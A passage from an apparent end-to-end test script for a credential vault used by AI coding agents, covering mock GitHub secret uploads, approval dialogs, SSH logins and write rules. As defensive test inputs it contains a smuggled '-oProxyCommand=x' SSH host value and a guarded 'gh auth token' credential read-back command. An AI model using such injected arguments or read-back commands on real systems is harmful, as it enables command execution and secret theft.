    def reply(self, code, obj=None):
        body = json.dumps(obj).encode() if obj is not None else b""
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def authed(self):
        return self.headers.get("Authorization") == f"Bearer {GH_TOKEN_MOCK}"

    def do_GET(self):
        if not self.authed():
            return self.reply(401, {"message": "Bad credentials"})
        path = self.path.split("?")[0]
        if path == "/user":
            return self.reply(200, {"login": "octo"})
        if path == "/repos/octo/ext":
            return self.reply(200, {"permissions": {"admin": True, "push": True, "pull": True}})
        if path == "/repos/octo/ext/actions/secrets":
            return self.reply(200, {"secrets": [{"name": n} for n in sorted(gh_secrets)]})
        if path == "/repos/octo/ext/actions/secrets/public-key":
            return self.reply(200, {"key_id": "k1", "key": base64.b64encode(bytes(range(32))).decode()})
        self.reply(404, {"message": "Not Found"})

    def do_PUT(self):
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        name = self.path.rsplit("/", 1)[1]
        puts.append((name, body, self.headers.get("Authorization")))
        existed = name in gh_secrets
        gh_secrets.add(name)
        self.reply(204 if existed else 201)


srv_g = http.server.ThreadingHTTPServer(("127.0.0.1", 0), FakeGitHub)
threading.Thread(target=srv_g.serve_forever, daemon=True).start()
gport = srv_g.server_address[1]
with open(os.path.join(home, "credentials.toml"), "a") as f:
    f.write(f"""
[credentials.github-mock]
service = "github"
url = "http://127.0.0.1:{gport}"
auth = {{ type = "bearer" }}
hosts = ["127.0.0.1:{gport}"]
added_by = "cli"
""")
    for n in ("cws-id", "cws-secret", "cws-refresh"):
        f.write(f"""
[credentials.{n}]
service = "generic"
url = "https://oauth2.googleapis.com"
auth = {{ type = "bearer" }}
hosts = ["oauth2.googleapis.com"]
added_by = "cli"
""")
with open(vault) as f:
    vj = json.load(f)
CWS = {"cws-id": "1234-abc.apps.googleusercontent.com", "cws-secret": "GOCSPX-e2eClientSecretValue42",
       "cws-refresh": "1//e2eRefreshTokenValue-0123456789"}
vj.update({"github-mock": GH_TOKEN_MOCK, **CWS})
with open(vault, "w") as f:
    json.dump(vj, f)
nopath = tempfile.mkdtemp()  # no gh on PATH: only the stored credential can upload
gargs = ["gh-secret", "--repo", "octo/ext", "--via", "github-mock",
         "CWS_CLIENT_ID=cws-id", "CWS_CLIENT_SECRET=cws-secret", "CWS_REFRESH_TOKEN=cws-refresh"]
dlog = os.path.join(home, "xdialog.log")
before = open(dlog).read().count("---") if os.path.exists(dlog) else 0
r = kx(*gargs, "--dry-run", answer="allow", PATH=nopath)
check("gh-secret --dry-run names the account and changes nothing",
      r.returncode == 0 and "signed in as octo, admin on octo/ext" in r.stdout
      and "replace CWS_REFRESH_TOKEN" in r.stdout and "create CWS_CLIENT_ID" in r.stdout and not puts,
      r.stdout + r.stderr)
r = kx(*gargs, answer="deny", PATH=nopath)
check("gh-secret: a no copies nothing", r.returncode != 0 and not puts, r.stderr)
r = kx(*gargs, answer="allow", PATH=nopath)
dialogs = open(dlog).read().split("---")[before:]
asked = [d for d in dialogs if "GitHub Actions?" in d]
check("gh-secret copies three secrets after one dialog per run",
      r.returncode == 0 and len(asked) == 2 and [n for n, _, _ in puts] ==
      ["CWS_CLIENT_ID", "CWS_CLIENT_SECRET", "CWS_REFRESH_TOKEN"]
      and "created CWS_CLIENT_ID" in r.stdout and "updated CWS_REFRESH_TOKEN" in r.stdout
      and "GitHub now lists all of them" in r.stdout, r.stdout + r.stderr + str(len(asked)))
check("gh-secret's dialog lists each secret and the real account",
      bool(asked) and "Copy 3 secrets" in asked[-1] and "CWS_CLIENT_SECRET  ←  cws-secret" in asked[-1]
      and "Uploaded as octo (admin there)" in asked[-1], asked[-1] if asked else "")
plain = list(CWS.values()) + [GH_TOKEN_MOCK]
check("gh-secret uploads only ciphertext",
      all(b["key_id"] == "k1" and len(base64.b64decode(b["encrypted_value"])) == 48 + len(CWS[c])
          and not any(v in json.dumps(b) for v in plain)
          for (n, b, _), c in zip(puts, ("cws-id", "cws-secret", "cws-refresh"))), puts)
log = open(os.path.join(home, "audit.log")).read()
check("gh-secret logs each copy, without values",
      log.count("\tGH-SECRET\t") == 3 and "via github-mock" in log and not any(v in log + r.stdout for v in plain))
r = kx("gh-secret", "--repo", "octo/elsewhere", "X=cws-id", "--via", "github-mock", answer="allow", PATH=nopath)
check("gh-secret explains a login that can't see the repo",
      r.returncode != 0 and "github-mock: signed in as octo, can't see octo/elsewhere" in r.stderr
      and "gh: " in r.stderr, r.stderr)

# ---- allow all: one dialog, then nothing asks in that folder except delete ----
proj = tempfile.mkdtemp()
os.mkdir(os.path.join(proj, ".git"))
inner = os.path.join(proj, "src")
os.mkdir(inner)
def kp(*args, answer="deny", cwd=inner, **kw):
    return subprocess.run([BIN, *args], env=dict(xenv, KEYMULE_TEST_DIALOG=answer, **kw),
                          capture_output=True, text=True, timeout=30, cwd=cwd)
r = kp("allow", answer="deny")
check("allow: a no keeps keymule asking", r.returncode != 0 and "keeps asking" in r.stderr, r.stderr)
r = kp("allow", answer="allow")
check("allow: one yes turns it on for the whole repo",
      r.returncode == 0 and "Allow all is on in" in r.stdout and "until you turn it off" in r.stdout, r.stdout + r.stderr)
built = os.path.join(proj, "agent-built-tool")  # like the Swift helper: built by the agent, not a script
os.symlink("/usr/bin/true", built)
r = kp("exec", "cws-secret", "--env", "X", "--", built, answer="deny")
check("allow all: an agent-built program runs with no dialog", r.returncode == 0, r.stderr)
r = kp("gh-secret", "--repo", "octo/ext", "--via", "github-mock", "A_NEW_ONE=cws-id", answer="deny", PATH=nopath)
check("allow all: gh-secret copies with no dialog", r.returncode == 0 and "created A_NEW_ONE" in r.stdout,
      r.stdout + r.stderr)
r = kp("reveal", "cws-id", answer="deny")
check("allow all: reveal shows it with no question", r.returncode == 0 and "Showed" in r.stdout, r.stdout + r.stderr)
r = kp("rm", "cws-id", "--dialog", answer="deny")
check("allow all: deleting still asks", r.returncode != 0 and "nothing was deleted" in r.stderr, r.stderr)
r = kp("exec", "cws-secret", "--env", "X", "--", "sh", "-c", "true", answer="deny")
check("allow all: shells run too", r.returncode == 0, r.stderr)
def guard_in(command, cwd):
    r = subprocess.run([BIN, "hook", "bash", "--agent", "codex"],
                       input=json.dumps({"tool_input": {"command": command}, "cwd": cwd}),
                       env=env, capture_output=True, text=True, timeout=10)
    return r.stdout.strip()
check("allow all: the read-back guard lets commands through", guard_in("gh auth token", inner) == "")
check("allow all: the guard still blocks in other folders", "block" in guard_in("gh auth token", tools))
def codex_paste(prompt, cwd, answer):
    r = subprocess.run([BIN, "hook", "prompt", "--agent", "codex"],
                       input=json.dumps({"prompt": prompt, "session_id": "e2e-x", "cwd": cwd}),
                       env=dict(xenv, KEYMULE_TEST_DIALOG=answer), capture_output=True, text=True, timeout=10)
    return r.stdout.strip()
PASTE = "ghp_e2ePasteTokenAbcdefghijklmnopqrstu9876"
out = codex_paste(f"use {PASTE}", inner, "deny")
check("allow all: a pasted secret is saved without a dialog",
      "allow all is on here" in out and PASTE not in out, out)
out = codex_paste("use ghp_e2eOtherTokenAbcdefghijklmnopqrst5432", tools, "send")
check("Codex paste: Send As Is in the dialog lets the message through", out == "", out)
r = kp("exec", "cws-secret", "--env", "X", "--", built, answer="deny", cwd=tools)
check("allow all: another folder still asks", r.returncode != 0 and "didn't allow" in r.stderr, r.stderr)
log = open(os.path.join(home, "audit.log")).read()
check("allow all: every skipped dialog is in the activity log",
      "\tALLOW-ALL-ON\t" in log and log.count("\tAUTO-ALLOW\t") >= 3)
r = kp("allow", "--status")
check("allow --status says where it's on", "Allow all is on in" in r.stdout, r.stdout)
r = kp("allow", "--off")
check("allow --off turns it off without asking", r.returncode == 0 and "keymule asks again" in r.stdout, r.stdout + r.stderr)
r = kp("exec", "cws-secret", "--env", "X", "--", built, answer="deny")
check("after --off, the agent-built program asks again (nothing was remembered)",
      r.returncode != 0 and "didn't allow" in r.stderr, r.stderr)

# ---- SSH logins -------------------------------------------------------------
SSH_PW = "e2e-ssh-pass word!"
session(KEYMULE_TEST_DIALOG=SSH_PW)
tools = {t["name"]: t for t in rpc("tools/list")["result"]["tools"]}
check("add_mcp_secret tells agents it's not for SSH logins",
      "Not for SSH logins" in tools["add_mcp_secret"]["description"])
err, out = call("add_ssh_credential", {"name": "vps-e2e", "host": "203.0.113.7", "username": "root",
                                       "description": "e2e VPS"})
check("add_ssh_credential saves an SSH login", not err and "keymule ssh vps-e2e" in out and SSH_PW not in out, out)
err, out = call("add_ssh_credential", {"name": "bad-e2e", "host": "-oProxyCommand=x", "username": "root"})
check("add_ssh_credential refuses an option as host", err, out)
err, out = call("add_mcp_secret", {"name": "vultr-e2e", "env": "SSHPASS", "description": "VPS root password"})
check("add_mcp_secret keeps its description", not err, out)
err, out = call("list_credentials", {})
lst = json.loads(out)
check("the SSH login is listed under credentials with its server",
      any(c["name"] == "vps-e2e" and c.get("server") == "root@203.0.113.7" for c in lst["credentials"]), out)
check("an MCP secret's description is listed",
      any(s["name"] == "vultr-e2e" and s["description"] == "VPS root password" for s in lst["mcp_server_secrets"]), out)
session(KEYMULE_TEST_DIALOG="deny")
err, out = call("convert_mcp_secret", {"name": "vultr-e2e", "to": "ssh", "host": "203.0.113.8", "username": "root"})
check("convert needs the user's yes", err and "didn't allow" in out, out)
session(KEYMULE_TEST_DIALOG="allow")
err, out = call("convert_mcp_secret", {"name": "vultr-e2e", "to": "ssh", "host": "203.0.113.8", "username": "root"})
check("convert_mcp_secret makes it an SSH login", not err and "now an SSH login" in out, out)
v = json.load(open(vault))
check("convert moved the value inside the vault",
      "mcp:vultr-e2e" not in v and secret_of(v["vultr-e2e"]) == SSH_PW, list(v))
lj = json.loads(subprocess.run([BIN, "list", "--json"], env=env, text=True, capture_output=True).stdout)
c = next(c for c in lj["credentials"] if c["name"] == "vultr-e2e")
check("list --json: kind ssh, server and description kept",
      c["kind"] == "ssh" and c["ssh"]["label"] == "root@203.0.113.8" and c["description"] == "VPS root password", c)
r = subprocess.run([BIN, "ssh", "vultr-e2e", "--", "uptime"], env=dict(env, KEYMULE_TEST_DIALOG="deny"),
                   text=True, capture_output=True, timeout=20)
check("keymule ssh asks before logging in", r.returncode != 0 and "didn't allow" in r.stderr, r.stderr)
keyfile = os.path.join(home, "id_e2e")
with open(keyfile, "w") as f:
    f.write("-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----\n")
r = subprocess.run([BIN, "edit", "vultr-e2e", "--key-file", keyfile], env=env, text=True, capture_output=True)
lj = json.loads(subprocess.run([BIN, "list", "--json"], env=env, text=True, capture_output=True).stdout)
c = next(c for c in lj["credentials"] if c["name"] == "vultr-e2e")
check("edit --key-file: logs in with the file, keeps the password",
      r.returncode == 0 and c["ssh"]["key_file"] and c["ssh"]["auth"].startswith("key file")
      and secret_of(json.load(open(vault))["vultr-e2e"]) == SSH_PW, (r.stderr, c))
r = subprocess.run([BIN, "edit", "vultr-e2e", "--key-file", keyfile + ".pub"], env=env, text=True, capture_output=True)
check("edit --key-file refuses a public key", r.returncode != 0, r.stderr)
r = subprocess.run([BIN, "exec", "vultr-e2e", "--", "true"], env=env, text=True, capture_output=True, timeout=20)
check("keymule exec points an SSH login at keymule ssh", r.returncode != 0 and "keymule ssh" in r.stderr, r.stderr)

# ---- token expiry ---------------------------------------------------------
session()
err, out = call("http_request", {"credential": "ci", "path": "/expiring"})
err2, out2 = call("list_credentials", {})
check("expiry: learned from the response header and flagged to the agent",
      not err and f'"expires": "{EXPIRES}"' in out2 and "expires in 3 days" in out2 and "rotate_credential" in out2,
      (out[:300], out2[:600]))
r = subprocess.run([BIN, "list"], env=env, text=True, capture_output=True)
check("expiry: keymule list warns", "⚠ expires in 3 days" in r.stdout and "keymule rotate ci" in r.stdout, r.stdout)
r = subprocess.run([BIN, "edit", "ci", "--expires", "2099-01-31"], env=env, text=True, capture_output=True)
lj = json.loads(subprocess.run([BIN, "list", "--json"], env=env, text=True, capture_output=True).stdout)
c = next(c for c in lj["credentials"] if c["name"] == "ci")
check("expiry: edit --expires sets a date", r.returncode == 0 and c["expires"] == "2099-01-31" and c["expires_in_days"] > 7, (r.stderr, c))
r = subprocess.run([BIN, "edit", "ci", "--expires", "soon"], env=env, text=True, capture_output=True)
check("expiry: edit --expires refuses a non-date", r.returncode != 0 and "2027-01-31" in r.stderr, r.stderr)
err, out = call("update_credential", {"name": "ci", "expires": "none"})
lj = json.loads(subprocess.run([BIN, "list", "--json"], env=env, text=True, capture_output=True).stdout)
c = next(c for c in lj["credentials"] if c["name"] == "ci")
check("expiry: update_credential clears it", not err and c["expires"] is None, (out, c))
# ---- write rules -----------------------------------------------------------
r = subprocess.run([BIN, "edit", "ci", "--writes", "deny"], env=env, text=True, capture_output=True)
check("writes: tightening needs no confirmation", r.returncode == 0, r.stderr)
session()
err, out = call("http_request", {"credential": "ci", "method": "POST", "path": "/rest/api/latest/queue/PROJ-PLAN", "body": {"x": 1}})
check("writes deny: a POST is refused and not sent",
      err and "read-only" in out and not any(p == "/rest/api/latest/queue/PROJ-PLAN" for _, p, _ in seen), out)
err, out = call("http_request", {"credential": "ci", "path": "/rest/api/latest/currentUser"})
check("writes deny: a GET still goes through", not err and "Ro Ro" in out, out)
err, out = call("list_credentials", {})
check("writes deny: list_credentials tells the agent", "read-only: only GET" in out, out)
r = subprocess.run([BIN, "edit", "ci", "--writes", "allow"], env=env, text=True, capture_output=True, stdin=subprocess.DEVNULL)
lj = json.loads(subprocess.run([BIN, "list", "--json"], env=env, text=True, capture_output=True).stdout)
c = next(c for c in lj["credentials"] if c["name"] == "ci")
check("writes: loosening without a terminal is refused", r.returncode != 0 and c["writes"] == "deny", (r.stderr, c))
with open(os.path.join(home, "credentials.toml")) as f:
    toml = f.read()
check("writes: the rule isn't in the editable file", "writes" not in toml, toml)
subprocess.run([BIN, "edit", "ci", "--writes", "ask"], env=env, text=True, capture_output=True, stdin=subprocess.DEVNULL)
lj = json.loads(subprocess.run([BIN, "list", "--json"], env=env, text=True, capture_output=True).stdout)
check("writes: deny -> ask without a terminal is refused too",
      next(c for c in lj["credentials"] if c["name"] == "ci")["writes"] == "deny")
# Set ask directly in the vault item (as a confirmed terminal edit would).
vj = json.load(open(vault))
raw = vj["ci"]
item = json.loads(raw[len("keymule-sealed-v1:"):])
item["writes"] = "ask"
vj["ci"] = "keymule-sealed-v1:" + json.dumps(item)
json.dump(vj, open(vault, "w"))
session(KEYMULE_TEST_DIALOG="deny")
before = len(seen)
err, out = call("http_request", {"credential": "ci", "method": "DELETE", "path": "/rest/api/latest/plan/PROJ-PLAN"})
check("writes ask: the user says no, nothing is sent", err and "did not allow" in out and len(seen) == before, out)
session(KEYMULE_TEST_DIALOG="allow")
err, out = call("http_request", {"credential": "ci", "method": "DELETE", "path": "/rest/api/latest/plan/PROJ-PLAN"})
check("writes ask: the user says yes, it's sent", not err and "HTTP 501" in out, out)
r = subprocess.run([BIN, "list"], env=env, text=True, capture_output=True)
check("writes ask: keymule list shows it", "asks before changes" in r.stdout, r.stdout)
# ---- opt-in install count --------------------------------------------------
pings = []


class PingH(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_POST(self):
        pings.append(json.loads(self.rfile.read(int(self.headers["Content-Length"]))))
        self.send_response(204)
        self.end_headers()


srv_p = http.server.ThreadingHTTPServer(("127.0.0.1", 0), PingH)
threading.Thread(target=srv_p.serve_forever, daemon=True).start()
penv = {k: v for k, v in env.items() if k not in ("CI", "DO_NOT_TRACK", "KEYMULE_NO_PING")}
penv["KEYMULE_PING_URL"] = f"http://127.0.0.1:{srv_p.server_address[1]}/api/ping"
r = subprocess.run([BIN, "ping"], env=penv, text=True, capture_output=True)
check("ping: nothing is sent before the user says yes", "not answered" in r.stdout and not pings, r.stdout)
r = subprocess.run([BIN, "ping", "on"], env=dict(penv, DO_NOT_TRACK="1"), text=True, capture_output=True)
check("ping: DO_NOT_TRACK stops it", not pings and "not sent yet" in r.stdout, r.stdout)
r = subprocess.run([BIN, "ping", "on"], env=penv, text=True, capture_output=True)
check("ping on: sends exactly id, version, os, arch",
      len(pings) == 1 and sorted(pings[0]) == ["arch", "id", "os", "version"] and len(pings[0]["id"]) == 32
      and "sent once" in r.stdout, (r.stdout, pings))
subprocess.run([BIN, "ping", "on"], env=penv, text=True, capture_output=True)
check("ping: only once per install", len(pings) == 1, pings)
r = subprocess.run([BIN, "ping", "off"], env=penv, text=True, capture_output=True)
check("ping off", r.stdout.strip() == "Install count: off", r.stdout)

print(f"\n{'ALL PASSED' if not fails else f'{fails} FAILED'}")
sys.exit(1 if fails else 0)
